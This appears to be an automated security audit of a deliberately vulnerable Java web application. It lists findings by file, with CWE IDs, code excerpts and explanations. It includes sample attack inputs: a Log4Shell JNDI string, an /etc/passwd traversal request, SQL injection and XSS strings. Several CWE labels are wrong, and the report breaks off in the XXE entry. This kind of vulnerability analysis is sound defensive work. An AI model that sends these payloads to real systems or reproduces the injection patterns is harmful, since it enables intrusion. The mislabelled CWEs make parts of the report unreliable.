
## src/main/java/org/joychou/RMI/Server.java

### HIGH RMI Endpoint Exposure with Default Configuration
- **File**: `src/main/java/org/joychou/RMI/Server.java`:15-23
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor), CWE-937 (Misuse of Java RMI)
- **Evidence**:
```java
17          Server obj = new Server();
18          Hello stub = (Hello) UnicastRemoteObject.exportObject(obj, 0);
19          LocateRegistry.createRegistry(1099);
20          Registry registry = LocateRegistry.getRegistry();
21          registry.bind("Hello", stub);
```
- **Explanation**: 
The RMI (Remote Method Invocation) server is configured to listen on port 1099, a well-known port for RMI services, without any evident security configurations (e.g., authentication, encryption, or access controls). This exposure can lead to several risks:
- **Unauthorized Access**: Without authentication, any client can invoke the `sayHello()` method, which, while seemingly harmless, indicates a broader security posture issue. More sensitive methods, if exposed similarly, could lead to data breaches or service exploitation.
- **Deserialization Attacks**: RMI is vulnerable to deserialization attacks if not properly secured. Although the provided code doesn't explicitly show deserialization of untrusted data, the lack of security hardening around the RMI setup increases the attack surface.
- **Service Discovery and Scanning**: Using a default port and lacking obfuscation or security through obscurity measures, the service is easily discoverable by potential attackers, who can then probe for vulnerabilities.

**Mitigation Recommendations**:
- Implement RMI over SSL (Secure Sockets Layer) for encryption.
- Enforce strict access controls and authentication for RMI services.
- Use non-standard, high-numbered ports and consider service obfuscation techniques.
- Regularly update and patch Java and RMI components to protect against known vulnerabilities.

## src/main/java/org/joychou/controller/CommandInject.java

### CRITICAL Command Injection Vulnerability
- **File**: `src/main/java/org/joychou/controller/CommandInject.java`
- **CWE**: CWE-78 (OS Command Injection)
- **Evidence**:
```java
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
ProcessBuilder builder = new ProcessBuilder(cmdList);
...
```
and
```java
String host = request.getHeader("host");
...
String[] cmdList = new String[]{"sh", "-c", "curl " + host};
ProcessBuilder builder = new ProcessBuilder(cmdList);
...
```
- **Explanation**: 
An attacker can exploit this vulnerability by injecting arbitrary system commands through the `filepath` parameter in the `/codeinject` endpoint or through the `Host` HTTP header in the `/codeinject/host` endpoint. This allows for the execution of unauthorized system commands, potentially leading to:
	* **Arbitrary Code Execution**: Allowing attackers to run any system command, which could result in data breaches, lateral movement, or even complete system compromise.
	* **Privilege Escalation**: Depending on the application's privileges, an attacker might exploit this to gain elevated access.
	* **Lateral Movement**: Executing commands that could spread malware or create backdoors.

**Additional Note for `/codeinject/sec` Endpoint:**
While this endpoint attempts to utilize `SecurityUtil.cmdFilter(filepath)` to mitigate command injection, without the implementation details of `cmdFilter`, its effectiveness cannot be assured. If the filtering is inadequate or improperly configured, this endpoint might still be vulnerable. However, based on the provided code, the primary and most clear vulnerabilities are highlighted above.

## src/main/java/org/joychou/controller/Cors.java

### HIGH 
- **File**: `src/main/java/org/joychou/controller/Cors.java`:25-31
- **CWE**: CWE-346 (Origin Validation Error)
- **Evidence**:
```java
@GetMapping("/vuln/origin")
public String vuls1(HttpServletRequest request, HttpServletResponse response) {
    String origin = request.getHeader("origin");
    response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
    response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
    return info;
}
```
- **Explanation**: 
This code is vulnerable to a security misconfiguration related to CORS (Cross-Origin Resource Sharing). By reflecting the `Origin` header from the request into the `Access-Control-Allow-Origin` response header without proper validation, an attacker can exploit this to perform unauthorized actions on behalf of other users. This is particularly risky since `Access-Control-Allow-Credentials` is set to `true`, allowing the browser to send credentials (e.g., cookies, authentication data) to the server. An attacker could host a malicious site that makes requests to this endpoint, potentially leading to credential exposure or unauthorized actions if a user is tricked into visiting the site while authenticated to the target domain.

---

### MEDIUM 
- **File**: `src/main/java/org/joychou/controller/Cors.java`:33-38
- **CWE**: CWE-346 (Origin Validation Error)
- **Evidence**:
```java
@GetMapping("/vuln/setHeader")
public String vuls2(HttpServletResponse response) {
    response.setHeader("Access-Control-Allow-Origin", "*");
    return info;
}
```
- **Explanation**: 
Setting `Access-Control-Allow-Origin` to `*` (wildcard) allows any domain to make cross-origin requests to this endpoint. While this might be intended for public APIs, combining it with `Access-Control-Allow-Credentials: true` (implicitly allowed in the context of the broader class settings) is contradictory and risky. The wildcard origin should never be used in conjunction with credential exposure, as it could lead to unauthorized access to user data if an attacker's site is visited by an authenticated user. However, in this specific snippet, the direct issue is the lack of credential allowance in the shown code, reducing the immediate risk to data exposure without credentials. The primary concern here is the potential for data exposure without proper origin validation, but since credentials aren't explicitly allowed in this method's shown response headers, the severity is somewhat mitigated compared to the first vulnerability.

---

### LOW 
- **File**: `src/main/java/org/joychou/controller/Cors.java`:41-45, 53-57, 65-79, 87-90, 98-101
- **CWE**: CWE-933 (Improper Implementation of Authentication and Authorization)
- **Evidence**:
```java
// Various endpoints with different CORS configurations
```
- **Explanation**: 
While not directly showing vulnerabilities, the variety of CORS configurations across multiple endpoints may indicate a lack of standardized security practices. This inconsistency can lead to oversight and potential security gaps. It's crucial to maintain a uniform, secure CORS policy across the application to prevent unintended access. However, without explicit misconfigurations shown in these sections (beyond the noted vulnerabilities), this is more of a maintenance and best practice concern rather than an immediate security threat.

## src/main/java/org/joychou/controller/Deserialize.java

### CRITICAL Insecure Deserialization
- **File**: `src/main/java/org/joychou/controller/Deserialize.java`:48-51
- **CWE**: CWE-502
- **Evidence**:
```java
ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
ObjectInputStream in = new ObjectInputStream(bytes);
in.readObject();
in.close();
```
- **Explanation**: This code deserializes user-controlled data from a cookie (`rememberMe`) without any validation or sanitization. An attacker can craft a malicious serialized object (e.g., using Commons-Collections gadgets, as hinted in the code comments) to achieve Remote Code Execution (RCE) on the server. The impact is critical, as it allows arbitrary code execution, potentially leading to full system compromise, data breaches, or lateral movement within the network.

### HIGH Insecure Deserialization (Partial Mitigation)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java`:75-78
- **CWE**: CWE-502
- **Evidence**:
```java
AntObjectInputStream in = new AntObjectInputStream(bytes);  
in.readObject();
in.close();
```
- **Explanation**: Although this part of the code attempts to mitigate deserialization vulnerabilities by using `AntObjectInputStream` (which likely has some form of protection against known exploits, such as blacklisting dangerous classes), the overall security posture is still questionable. The effectiveness of the mitigation depends on the implementation of `AntObjectInputStream` and its ability to keep up with new vulnerabilities. If an attacker finds a way to bypass these protections (e.g., using an unknown gadget or exploiting a vulnerability in the protection mechanism itself), RCE could still be achieved. The impact is high due to the potential for RCE, but the presence of some form of mitigation reduces the severity from critical.

### HIGH Insecure Jackson Deserialization
- **File**: `src/main/java/org/joychou/controller/Deserialize.java`:90-94
- **CWE**: CWE-502
- **Evidence**:
```java
ObjectMapper mapper = new ObjectMapper();
mapper.enableDefaultTyping();
Object obj = mapper.readValue(payload, Object.class);
mapper.writeValueAsString(obj);
```
- **Explanation**: Enabling default typing in Jackson's `ObjectMapper` for deserializing user-controlled input (`payload`) exposes the application to RCE vulnerabilities. This setting allows Jackson to infer types, which can lead to the instantiation of arbitrary classes, similar to the risks associated with Java's native deserialization. An attacker can craft a `payload` that, when deserialized, executes malicious code on the server. The impact is high due to the potential for RCE.

## src/main/java/org/joychou/controller/Fastjson.java

### CRITICAL] Insecure Deserialization via Fastjson
- **File**: `src/main/java/org/joychou/controller/Fastjson.java`:19-28
- **CWE**: CWE-502 (Deserialization of Untrusted Data)
- **Evidence**:
```java
JSONObject ob = JSON.parseObject(params);
return ob.get("name").toString();
```
- **Explanation**: 
The `JSON.parseObject(params)` call deserializes user-supplied input (`@RequestBody String params`) without validating or sanitizing it. This is a critical vulnerability because an attacker can craft a malicious JSON payload, similar to the one demonstrated in the `main` method (though not directly exploitable from `main`, it showcases the vulnerability), to achieve arbitrary code execution or extract sensitive data. The use of `Feature.SupportNonPublicField` in the `main` method further exacerbates the issue by allowing access to non-public fields, increasing the attack surface. An attacker could send a crafted POST request to `/fastjson/deserialize` with a payload designed to exploit known vulnerabilities in the Fastjson library or the Java ecosystem, potentially leading to remote code execution (RCE). **Immediate patching or updating of the Fastjson library to a secure version, alongside input validation and sanitization, is strongly recommended.**

## src/main/java/org/joychou/controller/FileUpload.java

### HIGH Path Traversal Vulnerability
- **File**: `src/main/java/org/joychou/controller/FileUpload.java`:62, 144
- **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory)
- **Evidence**:
```java
Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
Files.write(path, bytes);
...
Path path = Paths.get(UPLOADED_FOLDER + multifile.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: 
The application constructs the file path using the `UPLOADED_FOLDER` constant concatenated with the `file.getOriginalFilename()` (or `multifile.getOriginalFilename()`). This approach is vulnerable to path traversal attacks if an attacker manipulates the filename to include directory traversal sequences (e.g., `../` or `..\`). Although the upload location is `/tmp/`, which might seem less sensitive, an attacker could still potentially overwrite sensitive files elsewhere on the system if the application or server has elevated privileges or if the `/tmp` directory is used for temporary storage of sensitive data. Moreover, this vulnerability could be exploited to write malicious files to predictable locations, potentially leading to further exploitation (e.g., uploading a web shell if the traversal allows writing to a webroot directory, though less likely given the `/tmp` context). To mitigate, validate and sanitize the filename to prevent directory traversal, or use a secure method to generate and store uploaded files without relying on user-provided filenames for the path.

### MEDIUM Insecure File Upload (Insufficient Validation)
- **File**: `src/main/java/org/joychou/controller/FileUpload.java`:50-74 (singleFileUpload method)
- **CWE**: CWE-434 (Unrestricted Upload of File with Dangerous Type)
- **Evidence**:
```java
byte[] bytes = file.getBytes();
Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: 
The `singleFileUpload` method lacks robust validation and sanitization of the uploaded file, relying solely on checking if the file is empty. Unlike the `uploadPicture` method, it does not perform checks on the file's suffix, MIME type, or content to ensure it's a legitimate, non-malicious file. This oversight allows for the potential upload of dangerous file types (e.g., executables, malicious scripts) to the server, which could lead to security breaches if those files are executed or processed improperly. Enhance the method with comprehensive file validation (type, content, and context checks) similar to, or even more stringent than, those implemented in the `uploadPicture` method.

### LOW Predictable File Names (Information Disclosure)
- **File**: `src/main/java/org/joychou/controller/FileUpload.java`:175 (convert method)
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```java
UUID uuid = Generators.timeBasedGenerator().generate();
randomFilePath = UPLOADED_FOLDER + uuid + suffix;
```
- **Explanation**: 
Although the use of a time-based UUID generator (`Generators.timeBasedGenerator().generate()`) for file naming is a good practice for uniqueness, the predictability of the naming scheme (timestamp-based UUID + file suffix) might, in certain contexts, facilitate enumeration or guessing of recently uploaded files. This could potentially lead to information disclosure if an attacker can enumerate and access files based on predicted names. To further enhance security, consider adding an additional layer of randomness (e.g., a cryptographically secure pseudorandom number generator for a part of the filename) to make file names more unpredictable, or ensure access controls are robust to mitigate the impact of file name guessing.

## src/main/java/org/joychou/controller/Jwt.java

### MEDIUM 
- **File**: `src/main/java/org/joychou/controller/Jwt.java`:39, 60
- **CWE**: CWE-327 (Use of a Broken or Risky Cryptographic Algorithm), potentially related to CWE-780 (Use of RSA Algorithm without OAEP)

**Evidence**:
```java
39          String token = JwtUtils.generateTokenByJavaJwt(loginUser);
...
60          String nickname = JwtUtils.getNicknameByJavaJwt(user_cookie);
```

- **Explanation**: 
The provided code snippet does not directly expose the cryptographic algorithm used for JWT (JSON Web Token) generation and verification. However, the vulnerability classification is based on common pitfalls in JWT implementations. If `JwtUtils.generateTokenByJavaJwt` and `JwtUtils.getNicknameByJavaJwt` utilize a broken or risky cryptographic algorithm (e.g., using none, HS256 with a weak secret, or an insecure RSA configuration without proper padding like OAEP), this could lead to token tampering, forgery, or information disclosure.

**Specific Risks if Common JWT Pitfalls Apply:**
- **Token Tampering/Forgery:** If a weak algorithm or key is used, attackers might manipulate or forge tokens, leading to authenticated sessions being hijacked or escalated.
- **Information Disclosure:** Inadequate encryption could expose sensitive data embedded within the JWT.

**Recommendation for Mitigation:**
- Ensure `JwtUtils` uses a secure cryptographic algorithm (e.g., HS256 with a sufficiently strong, randomly generated secret, or RS256/RS384 with proper key management and OAEP for RSA).
- Verify the implementation against known secure JWT best practices (e.g., validating token issuer, audience, and expiration, and using secure key exchange and storage practices).
- **Note:** Without the `JwtUtils` code, this assessment focuses on potential risks commonly associated with JWT handling. Direct examination of `JwtUtils` is necessary for a definitive security evaluation.

## src/main/java/org/joychou/controller/Log4j.java

### CRITICAL] Log4Shell: Unrestricted JNDI Lookup in Log4j
- **File**: `src/main/java/org/joychou/controller/Log4j.java`:18-22
- **CWE**: CWE-601: Open Redirect (related to the broader Log4j vulnerability context, but primarily an issue of unrestricted JNDI lookup)
- **Evidence**:
```java
18 @RequestMapping(value = "/log4j")
19 public String log4j(String token) {
20     logger.error(token);
21     return token;
22 }
```
- **Explanation**: 
The code is vulnerable to the Log4Shell exploit (CVE-2021-44228), a critical vulnerability in the Apache Log4j library. When user-input data (`token`) is directly logged without sanitization, an attacker can inject a malicious JNDI (Java Naming and Directory Interface) lookup, leading to Remote Code Execution (RCE) on the server. By crafting a specific `token` (e.g., `${jndi:ldap://127.0.0.1:1389/0iun75}`), an attacker can force the server to make an LDAP request to a malicious server, potentially leading to the execution of arbitrary code. The impact is severe, allowing attackers to gain full control over the affected system. **Immediate update of the Log4j library to the latest version is crucial to mitigate this vulnerability.**

## src/main/java/org/joychou/controller/PathTraversal.java

### HIGH Path Traversal Vulnerability
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java`:24-27
- **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory ('Path Traversal'))
- **Evidence**:
```java
@GetMapping("/path_traversal/vul")
public String getImage(String filepath) throws IOException {
    return getImgBase64(filepath);
}
...
private String getImgBase64(String imgFile) throws IOException {
    ...
    File f = new File(imgFile);
    byte[] data = Files.readAllBytes(Paths.get(imgFile));
    ...
}
```
- **Explanation**: 
An attacker can exploit this vulnerability by manipulating the `filepath` parameter in the `/path_traversal/vul` endpoint to access arbitrary files on the server, potentially leading to sensitive data exposure. For example, submitting a request like `http://localhost:8080/path_traversal/vul?filepath=../../../../../etc/passwd` could reveal the contents of the `/etc/passwd` file. The impact includes unauthorized access to sensitive system or application files, which could further facilitate more severe attacks, such as obtaining credentials or exploiting known vulnerabilities in libraries/configuration files. 

**Note**: The `/path_traversal/sec` endpoint appears to implement a security measure using `SecurityUtil.pathFilter()`, but the vulnerability report focuses on the explicitly vulnerable code path as requested.

## src/main/java/org/joychou/controller/QLExpress.java

### CRITICAL Remote Code Execution (RCE) via Unrestricted Expression Evaluation
- **File**: `src/main/java/org/joychou/controller/QLExpress.java`:20-29
- **CWE**: CWE-94 (Code Injection)
- **Evidence**:
```java
String express = WebUtils.getRequestBody(req);
...
Object r = runner.execute(express, context, null, true, false);
```
- **Explanation**: 
An attacker can exploit the `vuln1` endpoint by sending a malicious QL Express expression in the request body, which can lead to Remote Code Execution (RCE). The provided example in the comment (loading a class from a remote URL) demonstrates the severity. Since there are no restrictions on what can be executed (as seen in the contrast with the `/sec` endpoint which attempts to restrict methods), an attacker can inject arbitrary Java code, potentially allowing for full system compromise, data exfiltration, or lateral movement. The impact is critical due to the potential for unbounded code execution.

### HIGH Inadequate Security Configuration for Expression Evaluation
- **File**: `src/main/java/org/joychou/controller/QLExpress.java`:31-43
- **CWE**: CWE-276 (Incorrect Default Permissions)
- **Evidence**:
```java
QLExpressRunStrategy.setForbidInvokeSecurityRiskMethods(true);
QLExpressRunStrategy.addSecureMethod(String.class, "length");
...
Object r = runner.execute(express, context, null, true, false);
```
- **Explanation**: 
Although the `/sec` endpoint attempts to secure the QL Express evaluation by forbidding the invocation of security-risk methods and only allowing `java.lang.String#length()`, this configuration is overly restrictive for some use cases but may still not cover all potential security risks. More critically, relying solely on this method whitelisting for security might not prevent all types of attacks, especially if there are other exploitable methods or if the configuration can be bypassed. The security posture is improved over the `/vuln1` endpoint but remains potentially inadequate against determined attackers, especially if the express evaluation's scope isn't tightly controlled or if dependencies introduce unforeseen vulnerabilities.

## src/main/java/org/joychou/controller/Rce.java

### CRITICAL] Remote Code Execution (RCE) via Unvalidated User Input
- **File**: `src/main/java/org/joychou/controller/Rce.java`
- **CWE**: CWE-94 (Code Injection), CWE-78 (OS Command Injection), CWE-95 (Eval Injection), CWE-502 (Deserialization of Untrusted Data)
- **Evidence**:
```java
// Excerpts from the vulnerable code

// 1. OS Command Injection via Runtime.exec()
31 public String CommandExec(String cmd) {
32     Runtime run = Runtime.getRuntime();
33     ...
36     Process p = run.exec(cmd);

// 2. OS Command Injection via ProcessBuilder
62 public String processBuilder(String cmd) {
68     String[] arrCmd = {"/bin/sh", "-c", cmd};
69     ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);

// 3. Code Injection via JavaScript Engine
94 public void jsEngine(String jsurl) {
97     ScriptEngine engine = new ScriptEngineManager().getEngineByName("js");
100    engine.eval(cmd, bindings);

// 4. Deserialization of Untrusted Data (YAML)
110 public void yarm(String content) {
112    Yaml y = new Yaml();
113    y.load(content);

// 5. Code Injection via Groovy Shell
126 public void groovyshell(String content) {
128    GroovyShell groovyShell = new GroovyShell();
129    groovyShell.evaluate(content);
```
- **Explanation**: This controller contains multiple, severe Remote Code Execution (RCE) vulnerabilities, each allowing an attacker to execute arbitrary code on the server:
    1. **OS Command Injection**: The `CommandExec` and `processBuilder` methods directly execute user-provided input as system commands, enabling attackers to run any command with the server's privileges.
    2. **JavaScript Engine Code Injection**: The `jsEngine` method evaluates a JavaScript URL provided by the user, which can lead to executing malicious JavaScript code, potentially allowing access to the server's environment.
    3. **Deserialization of Untrusted Data (YAML)**: The `yarm` method loads YAML content from user input without proper safeguards, making it vulnerable to YAML deserialization attacks, which can lead to RCE.
    4. **Groovy Shell Code Injection**: The `groovyshell` method evaluates user-provided Groovy code, directly exposing the server to RCE attacks by allowing execution of arbitrary Groovy (and by extension, Java) code.

**Impact**: An attacker can exploit these vulnerabilities to gain complete control over the server, execute arbitrary system commands, access sensitive data, or use the server as a pivot point for further malicious activities.

## src/main/java/org/joychou/controller/SQLI.java

### HIGH SQL Injection (Classic)
- **File**: `src/main/java/org/joychou/controller/SQLI.java`:65
- **CWE**: CWE-89
- **Evidence**:
```java
String sql = "select * from users where username = '" + username + "'";
logger.info(sql);
ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: An attacker can exploit this vulnerability by injecting malicious SQL code through the `username` parameter. For example, setting `username` to `joychou' OR '1'='1` would result in the SQL query `select * from users where username = 'joychou' OR '1'='1'`, potentially leading to unauthorized data access or extraction. The impact is high due to the potential for data breaches or escalation of privileges.

### HIGH SQL Injection (MyBatis - Vulnerable Methods)
- **File**: 
  - `src/main/java/org/joychou/controller/SQLI.java`:181 (mybatisVuln01)
  - `src/main/java/org/joychou/controller/SQLI.java`:191 (mybatisVuln02)
  - `src/main/java/org/joychou/controller/SQLI.java`:201 (mybatisVuln03)
- **CWE**: CWE-89
- **Evidence**:
```java
// mybatisVuln01
return userMapper.findByUserNameVuln01(username);

// mybatisVuln02
return userMapper.findByUserNameVuln02(username);

// mybatisVuln03 (Order by Injection)
return userMapper.findByUserNameVuln03(sort);
```
- **Explanation**: Similar to the classic SQL injection, these MyBatis methods are vulnerable because they directly incorporate user-input (`username` and `sort`) into SQL queries without proper parameterization or sanitization. This allows attackers to inject malicious SQL, potentially leading to data breaches or unauthorized access. The impact is high due to the sensitivity of the data at risk.

### MEDIUM Incorrect Use of PreparedStatement
- **File**: `src/main/java/org/joychou/controller/SQLI.java`:150
- **CWE**: CWE-89 (related, but more accurately CWE-564: SQL Injection: Hibernate)
- **Evidence**:
```java
String sql = "select * from users where username = '" + username + "'";
PreparedStatement st = con.prepareStatement(sql);
```
- **Explanation**: Although `PreparedStatement` is used, the SQL query is constructed by concatenating user input, which negates the protection against SQL injection that `PreparedStatement` is meant to provide. However, the severity is medium here because the primary issue (direct input inclusion) is more about misuse of a security feature rather than a direct, high-impact vulnerability like the others. The impact can still be significant if exploited, but the context (incorrect use of a security feature) slightly mitigates the severity in this specific reporting format.

## src/main/java/org/joychou/controller/SSRF.java

### HIGH Server-Side Request Forgery (SSRF)
- **File**: `src/main/java/org/joychou/controller/SSRF.java`
- **CWE**: CWE-918 (Server-Side Request Forgery)
- **Evidence**:
```java
// Vulnerable methods with no validation or insufficient validation leading to SSRF
@GetMapping("/urlConnection/vuln")
public String URLConnectionVuln(String url) {
    return HttpUtils.URLConnection(url);
}

@GetMapping("/httpURLConnection/vuln")
public String httpURLConnectionVuln(@RequestParam String url) {
    return HttpUtils.HttpURLConnection(url);
}

// ... (similar patterns in other methods like /openStream, /HttpSyncClients/vuln, /restTemplate/vuln1, /restTemplate/vuln2, /hutool/vuln, /dnsrebind/vuln)
```
- **Explanation**: 
  An attacker can exploit the SSRF vulnerability by manipulating the `url` parameter in various endpoints (e.g., `/urlConnection/vuln`, `/httpURLConnection/vuln`, `/openStream`, `/HttpSyncClients/vuln`, `/restTemplate/vuln1`, `/restTemplate/vuln2`, `/hutool/vuln`, and `/dnsrebind/vuln`) to force the server to make unauthorized requests. This could lead to:
  - **Internal Network Scanning**: Accessing internal services not exposed to the public.
  - **Data Exfiltration**: If the server can access sensitive data, an attacker might retrieve it.
  - **Remote Service Exploitation**: If the targeted internal service has vulnerabilities, an attacker could exploit them.
  - **Denial of Service (DoS)**: Overwhelming internal services with requests.

  **Mitigation**:
  - Implement strict validation and whitelisting for URLs in all affected methods.
  - Use a proxy or network configuration to limit server outbound traffic to only necessary destinations.
  - Regularly review and update dependencies to prevent exploitation of known vulnerabilities in libraries like Hutool.

### MEDIUM Insecure Direct Object Reference (IDOR) / Potential Path Traversal
- **File**: `src/main/java/org/joychou/controller/SSRF.java`
- **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory ('Path Traversal')) / CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```java
@GetMapping("/openStream")
public void openStream(@RequestParam String url, HttpServletResponse response) throws IOException {
    // ...
    URL u = new URL(url);
    // ...
    String downLoadImgFileName = WebUtils.getNameWithoutExtension(url) + "." + WebUtils.getFileExtension(url);
    response.setHeader("content-disposition", "attachment;fileName=" + downLoadImgFileName);
    // ...
}
```
- **Explanation**:
  - **Potential Path Traversal/IDOR**: Although the `openStream` method seems to handle URLs, the naming suggests potential misuse for file downloads. If `url` is misinterpreted as a file path or if there's a logic flaw in `WebUtils.getNameWithoutExtension(url)` and `WebUtils.getFileExtension(url)`, it could lead to unintended file access or naming, potentially facilitating path traversal or IDOR attacks if the server mistakenly processes it as a local file path.
  
  **Mitigation**:
  - Ensure `url` in `openStream` is strictly validated as an HTTP(S) URL and cannot be misinterpreted as a local file path.
  - Review `WebUtils.getNameWithoutExtension` and `WebUtils.getFileExtension` to prevent any potential path manipulation vulnerabilities.
  - Implement robust logging and monitoring to quickly identify and respond to potential exploitation attempts.

## src/main/java/org/joychou/controller/SSTI.java

### CRITICAL Server-Side Template Injection (SSTI)
- **File**: `src/main/java/org/joychou/controller/SSTI.java`:26-38
- **CWE**: CWE-917: Server-Side Template Injection
- **Evidence**:
```java
26 @GetMapping("/velocity")
27 public void velocity(String template) {
...
37 Velocity.evaluate(context, swOut, "test", template);
```
- **Explanation**: 
An attacker can inject malicious template code through the `template` parameter in the `/ssti/velocity` endpoint. Since the `Velocity.evaluate` method directly executes the provided template, an attacker can leverage this to perform arbitrary Java code execution. The example in the comment (line 21) demonstrates executing a system command to open a calculator on MacOS, but the actual risk is much broader, potentially leading to:
	* Arbitrary system command execution
	* Data breaches (e.g., accessing sensitive data)
	* Lateral movement within the network
	* Complete system compromise

**Note**: The comment in the code itself hints at the vulnerability and suggests avoiding the use of `Velocity.evaluate` as a fix, but the vulnerable code remains in place.

## src/main/java/org/joychou/controller/SpEL.java

### CRITICAL SpEL Injection Vulnerability
- **File**: `src/main/java/org/joychou/controller/SpEL.java`
- **CWE**: CWE-917: Expression Language Injection
- **Evidence**:
```java
// Vulnerable methods with evidence of SpEL injection
public String spel_vuln1(String value) {
    ExpressionParser parser = new SpelExpressionParser();
    return parser.parseExpression(value).getValue().toString(); // <--- VULNERABLE CODE (Line 27)

public String spel_vuln2(String value) {
    StandardEvaluationContext context = new StandardEvaluationContext();
    SpelExpressionParser parser = new SpelExpressionParser();
    Expression expression = parser.parseExpression(value, new TemplateParserContext());
    Object x = expression.getValue(context);    // <--- VULNERABILITY POINT (Line 40)
    return x.toString();   // response
```
- **Explanation**: 
An attacker can exploit the `spel_vuln1` and `spel_vuln2` endpoints by sending crafted SpEL (Spring Expression Language) expressions as the `value` parameter. This allows for arbitrary code execution, as the expressions are evaluated with potentially high privileges, depending on the application's deployment context. For example, an attacker could execute system commands (as hinted in the code comments, e.g., opening an application or, more maliciously, executing harmful system commands). The impact is critical due to the potential for remote code execution (RCE), leading to full system compromise, data breaches, or lateral movement within a network. 

**Note**: The `spel_sec` method is mentioned as using `SimpleEvaluationContext` for read-only data binding, which is an attempt to mitigate such vulnerabilities by restricting the evaluation context, but the vulnerable methods (`spel_vuln1` and `spel_vuln2`) remain exploitable.

## src/main/java/org/joychou/controller/URLRedirect.java

### HIGH Open Redirect Vulnerability
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java`:31-34, 43-46, 55-56
- **CWE**: CWE-601: URL Redirection to Untrusted Site ('Open Redirect')
- **Evidence**:
```java
// Excerpt 1: Unvalidated redirect
public String redirect(@RequestParam("url") String url) {
    return "redirect:" + url;
}

// Excerpt 2: Unvalidated 301 redirect
response.setHeader("Location", url);

// Excerpt 3: Unvalidated 302 redirect
response.sendRedirect(url);
```
- **Explanation**: 
An attacker can exploit the open redirect vulnerabilities in the `redirect`, `setHeader`, and `sendRedirect` methods by manipulating the `url` parameter to redirect users to malicious websites. This can lead to phishing attacks, malware distribution, or further exploitation of client-side vulnerabilities. Since the application blindly redirects to any provided URL without validation, an attacker could craft a link (e.g., `http://localhost:8080/urlRedirect/redirect?url=http://malicious-site.com`) that, when clicked by a user, would redirect them to the attacker's site, potentially compromising the user's security. The impact is heightened because it can be used to bypass security controls that rely on the trust associated with the original domain.

## src/main/java/org/joychou/controller/XSS.java

### HIGH Cross-Site Scripting (XSS) - Reflective
- **File**: `src/main/java/org/joychou/controller/XSS.java`:27-31
- **CWE**: CWE-79
- **Evidence**:
```java
@RequestMapping("/reflect")
@ResponseBody
public static String reflect(String xss) {
    return xss;
}
```
- **Explanation**: This endpoint (`/xss/reflect`) directly reflects the `xss` parameter back to the user without any encoding or validation, making it vulnerable to Reflective XSS attacks. An attacker can craft a URL (e.g., `http://localhost:8080/xss/reflect?xss=<script>alert(1)</script>`) and trick victims into visiting it, executing the script in the context of the victim's browser, potentially leading to session hijacking, sensitive data exposure, or further malicious activities.

### HIGH Cross-Site Scripting (XSS) - Stored
- **File**: 
  - **Storage**: `src/main/java/org/joychou/controller/XSS.java`:40-46
  - **Retrieval**: `src/main/java/org/joychou/controller/XSS.java`:55-59
- **CWE**: CWE-79
- **Evidence**:
```java
// Storage
@RequestMapping("/stored/store")
@ResponseBody
public String store(String xss, HttpServletResponse response) {
    Cookie cookie = new Cookie("xss", xss);
    response.addCookie(cookie);
    return "Set param into cookie";
}

// Retrieval
@RequestMapping("/stored/show")
@ResponseBody
public String show(@CookieValue("xss") String xss) {
    return xss;
}
```
- **Explanation**: This is a Stored XSS vulnerability. The `/stored/store` endpoint stores user-input (`xss`) in a cookie without validation or encoding. The `/stored/show` endpoint then retrieves and displays this input directly, allowing an attacker to inject malicious scripts. By tricking a user into storing a malicious script (via `/stored/store` with a crafted `xss` parameter) and then accessing `/stored/show`, the script executes in the user's browser, potentially leading to severe security breaches, including but not limited to, account takeovers and data theft.

## src/main/java/org/joychou/controller/XStreamRce.java

### CRITICAL Insecure Deserialization (XStream RCE)
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java`:27-29
- **CWE**: CWE-502 (Deserialization of Untrusted Data)
- **Evidence**:
```java
XStream xstream = new XStream(new DomDriver());
xstream.addPermission(AnyTypePermission.ANY); 
xstream.fromXML(xml);
```
- **Explanation**: 
An attacker can exploit this vulnerability by sending a crafted XML payload in the request body to the `/xstream` endpoint. The use of `xstream.addPermission(AnyTypePermission.ANY)` effectively disables all security restrictions in XStream, allowing an attacker to instantiate any class, potentially leading to:
	* **Remote Code Execution (RCE)**: If an attacker can instantiate and manipulate classes that interact with the system (e.g., executing system commands, loading malicious classes), they can execute arbitrary code on the server.
	* **Denial of Service (DoS)**: By instantiating classes in a way that consumes excessive resources.
	* **Exfiltration of sensitive data**: Depending on the classes instantiated and the application's environment.

**Mitigation** (as hinted in the code comments, but with additional context):
- **Update XStream to version 1.4.11 or later**, which includes security patches for known vulnerabilities.
- **Remove or restrict the use of `AnyTypePermission.ANY`**: Instead, explicitly define permissions for known, safe types that your application expects to deserialize. This significantly reduces the attack surface.

## src/main/java/org/joychou/controller/XXE.java

### HIGH] XML External Entity (XXE) Vulnerability
- **File**: `src/main/java/org/joychou/controller/XXE.java`
- **CWE**: CWE-611
- **Evidence**:
```java
// Vulnerable methods (excerpt for brevity)
public String xmlReaderVuln(HttpServletRequest request) {
    ...
    XMLReader xmlReader = XMLReaderFactory.createXMLReader();
    xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
    ...
}

public String SAXBuilderVuln(HttpServletRequest request) {
    ...
    SAXBuilder builder = new SAXBuilder();
    builder.build(new InputSource(new StringReader(body)));  // cause xxe
    ...
}

// Similar patterns in:
// - SAXReaderVuln
// - SAXParserVuln
// - DigesterVuln
// - DocumentBuilderVuln (using request.getInputStream)
// - DocumentHelper (if using dom4j version < 2.1.1)
// - XMLReaderVuln
```
- **Explanation**: 
